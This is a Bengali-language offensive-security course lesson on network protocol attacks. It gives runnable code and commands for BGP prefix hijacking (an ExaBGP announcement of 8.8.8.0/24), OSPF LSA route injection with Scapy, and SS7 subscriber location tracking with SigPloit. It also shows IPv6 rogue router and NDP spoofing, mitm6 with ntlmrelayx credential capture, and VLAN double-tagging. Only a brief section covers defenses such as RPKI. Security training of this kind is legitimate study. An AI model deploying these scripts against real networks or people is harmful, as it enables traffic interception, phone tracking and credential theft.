# ক্লাস ১২: Network Protocol Exploitation — BGP Hijack, OSPF, SS7 🌐

> **লেভেল:** Elite | **পূর্বশর্ত:** Networking (TCP/IP, routing), Wireshark

---

## 🎯 এই ক্লাসে যা শিখব

- BGP (Border Gateway Protocol) hijacking
- OSPF poisoning ও route injection
- VLAN hopping ও ARP spoofing advanced
- SS7 telecom network attacks
- IPv6 attack surface
- Network protocol fuzzing

---

## 🌍 BGP Hijacking

BGP হলো Internet-এর routing protocol — সব ISP এটা ব্যবহার করে।

```
Normal BGP routing:
AS100 (Google) → announces 8.8.8.0/24
All internet routes traffic to AS100 for 8.8.8.x

BGP Hijack Attack:
Malicious ISP (AS999) → announces 8.8.8.0/24 with shorter path!
Some routers now route 8.8.8.x to AS999 instead!
→ Traffic interception!
```

### BGP Attack Techniques

```python
#!/usr/bin/env python3
# BGP simulation with ExaBGP

# ExaBGP configuration (exabgp.conf)
config = """
neighbor 192.168.1.1 {
    router-id 192.168.1.2;
    local-address 192.168.1.2;
    local-as 64999;
    peer-as 64512;

    family {
        inet unicast;
    }

    process announce-routes {
        run python3 /tmp/bgp_announce.py;
        encoder json;
    }
}
"""

# bgp_announce.py - route inject করুন
import sys
import time

# Victim ASN-র prefix চুরি করুন
HIJACK_PREFIX = "8.8.8.0/24"  # Google's DNS (example)
LEGITIMATE_AS_PATH = "64999 13335"  # আমাদের AS → Cloudflare

print(f"announce route {HIJACK_PREFIX} next-hop self as-path [{LEGITIMATE_AS_PATH}]")
sys.stdout.flush()

while True:
    time.sleep(60)  # Keep alive
```

### BGP Security (Defense)

```bash
# RPKI (Resource Public Key Infrastructure) চেক করুন
# Prevents BGP hijacking by authenticating route origins

# IRR (Internet Routing Registry) lookup
whois -h whois.radb.net -- '-i origin AS15169' | grep route

# BGPmon দিয়ে monitor করুন
# https://bgpmon.net

# ROA (Route Origin Authorization) validation
# Use Cloudflare RPKI validator
curl https://rpki.cloudflare.com/api/v1/status
```

---

## 🔀 OSPF Route Injection

```python
#!/usr/bin/env python3
# Scapy দিয়ে OSPF route injection

from scapy.all import *
from scapy.contrib.ospf import *

TARGET_ROUTER = "192.168.1.1"
OUR_IP = "192.168.1.100"
FAKE_ROUTE = "10.0.0.0/8"  # Inject করব এই route

def ospf_lsa_inject():
    """OSPF LSA flood করে fake route inject করুন"""

    # OSPF Hello packet (neighbor establish করুন)
    hello = (
        IP(src=OUR_IP, dst="224.0.0.5", ttl=1) /  # AllSPFRouters multicast
        OSPF_Hdr(type=1, src="1.1.1.1", area="0.0.0.0") /
        OSPF_Hello(
            hellointerval=10,
            deadinterval=40,
            router=10,  # Priority
            designated="192.168.1.1"
        )
    )

    send(hello, iface="eth0", count=5)
    print("[*] OSPF Hello sent")

    # LSA flood: fake route আমাদের IP দিয়ে
    lsa_update = (
        IP(src=OUR_IP, dst="224.0.0.5", ttl=1) /
        OSPF_Hdr(type=4, src="1.1.1.1", area="0.0.0.0") /
        OSPF_LSUpd(lsacount=1) /
        OSPF_Router_LSA(
            type=1,
            id="1.1.1.1",
            adrouter="1.1.1.1",
            seq=0x80000001,
            linklist=[
                OSPF_Link(
                    id=FAKE_ROUTE.split('/')[0],
                    data="255.0.0.0",
                    type=3,  # Stub network
                    metric=10
                )
            ]
        )
    )

    send(lsa_update, iface="eth0")
    print(f"[+] Fake route {FAKE_ROUTE} injected!")

ospf_lsa_inject()
```

---

## 🔊 SS7 Attack Basics

SS7 (Signaling System 7) — GSM/telephony কোর protocol।

```
SS7 Vulnerabilities:
1. Location tracking (MAP SendRoutingInfo)
2. SMS interception (MMS Relay)
3. Call forwarding (MAP RegisterSS)
4. IMSI grabbing

Attack prerequisites:
- SS7 network access (ISP/telecom company account)
- SS7 gateway (commercial or rogue)
- Target phone number

Attack Flow:
1. sendRoutingInfoForSM → get IMSI
2. provideSubscriberInfo → get current location (cell tower)
3. registerSS (call forwarding) → redirect calls to us
4. Intercept calls/SMS
```

```python
# SS7 simulation (educational - SigPloit)
# git clone https://github.com/SigPloiter/SigPloit

# Location tracking attack
from sigploit.MAP import *
from sigploit.connections import SS7conn

conn = SS7conn(host="ss7_gateway_ip", port=2905)

# Send Location Request
location_req = MAP_SendRoutingInfoForSM()
location_req.msisdn = "+8801XXXXXXXXX"  # Target

response = conn.send(location_req)
print(f"[*] IMSI: {response.imsi}")
print(f"[*] MSC: {response.networkNode}")
```

---

## 🔌 IPv6 Attack Surface

```bash
# IPv6 এ নতুন attack vectors আছে

# NDP Spoofing (ARP spoofing equivalent)
# fake-router6 দিয়ে router advertisement inject করুন
sudo apt install thc-ipv6

# Rogue router advertisement
sudo fake_router6 eth0 2001:db8::/32

# NDP neighbor spoofing
sudo parasite6 eth0

# SLAAC Attack (IPv6 address assign force করুন)
sudo flood_router6 eth0

# DHCPv6 rogue server
sudo darth6 eth0 2001:db8:: 2001:db8::1

# Mitm6 - Default gateway mitm (very effective!)
sudo python3 mitm6.py -d domain.local -i eth0
# impacket ntlmrelayx.py দিয়ে credentials capture করুন
```

---

## 🕸️ VLAN Hopping

```bash
# Double tagging attack (802.1Q)
# আমাদের VLAN 10 থেকে VLAN 20-তে পৌঁছান

# Scapy দিয়ে double-tagged packet
from scapy.all import *

# 802.1Q double tag
pkt = (
    Ether(dst="ff:ff:ff:ff:ff:ff") /
    Dot1Q(vlan=1) /          # Native VLAN (trunk default)
    Dot1Q(vlan=20) /         # Target VLAN
    IP(dst="10.20.0.1") /
    ICMP()
)

sendp(pkt, iface="eth0")
print("[+] Double-tagged frame sent!")

# DTP (Dynamic Trunking Protocol) attack
# Negotiate trunk mode with switch
yersinia -G  # GUI mode
# Select DTP → Enable Trunk
```

---

## 🛠️ Network Attack Tools

| Tool          | ব্যবহার                |
| ------------- | ---------------------- |
| **Bettercap** | ARP/DNS/HTTPS MitM     |
| **Responder** | LLMNR/NBT-NS poisoning |
| **mitm6**     | IPv6 MitM              |
| **ExaBGP**    | BGP session simulation |
| **Yersinia**  | L2 protocol attacks    |
| **THC-IPv6**  | IPv6 attack suite      |
| **SigPloit**  | SS7 testing            |

---

## ✅ চেকলিস্ট

- [ ] BGP hijacking concept বুঝেছি
- [ ] OSPF LSA injection lab করেছি
- [ ] ARP spoofing + MitM করেছি (bettercap)
- [ ] SS7 attack theory বুঝেছি
- [ ] IPv6 NDP spoofing test করেছি
- [ ] VLAN hopping double-tagging বুঝেছি
- [ ] Network traffic intercept করে analyze করেছি
